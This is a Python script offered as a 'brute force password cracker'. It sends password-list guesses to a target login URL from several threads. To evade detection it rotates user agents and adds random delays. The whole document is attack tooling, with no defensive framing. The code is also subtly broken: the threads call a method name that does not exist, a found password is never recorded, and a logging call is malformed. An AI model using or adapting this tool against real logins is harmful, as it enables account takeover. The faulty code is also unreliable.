import requests
import threading
import time 
import random
import logging

logging.basicConfig(filename='app.log', level=logging.DEBUG)

def load_pass(file_path):
    with open(file_path, 'r') as f:
        password = f.readlines()
        password = [p.strip() for p in password]
        return password
    
class BruteForce:
    def __init__(self, url, username, error_msg):
        self.url = url
        self.username = username
        self.error_msg = error_msg
        self.found = False
    
    def test_pass(self, password):
        try:
            user_agents = random.choice(["Mozilla/5.0", "Chrome/83.0.1"])
            headers = {'User-Agent': user_agents}
            data = {'username': self.username, 'password': password}
            resp = requests.post(self.url, headers=headers, data=data, timeout=5)
            if resp.status_code == 200:
                if self.error_msg in resp.text:
                    return False
                else:
                    return True
        except Exception as e:
            logging.error("Error: ", e)
            pass
        return False
    
    def crack_pass(self, passwords):
        for password in passwords:
            delay = random.uniform(1, 3)
            logging.debug(f'Trying password {password}, delaying {delay} secs')
            time.sleep(delay)
            if self.found:
                with open('found_password.txt', 'w') as f:
                    f.write(f"{self.username}:{password}")
                break
            self.test_pass(password=password)
    
def main():
    print("Welcome to the brute force password cracker!")
    
    url = input("Enter URL: ")
    username = input("Enter username: ")
    error_msg = input("Enter error message: ")
    password_file = input("Enter password file path: ")
    
    passwords = load_pass(password_file)
    
    bruteforcer = BruteForce(url, username, error_msg)
    threads = []
    for i in range(5):
        t = threading.Thread(target=bruteforcer.crack_passwords, args=(passwords,))
        threads.append(t)
        t.start()
    print("Cracking passwords...")
    for t in threads:
        t.join()
    
    print("Done!")



if __name__ == "__main__":
    while True:
        start = input("Start brute force attack? (y/n): ")
        if start.lower() == 'y':
            main()
            break
        else:
            print("Exiting...")
            break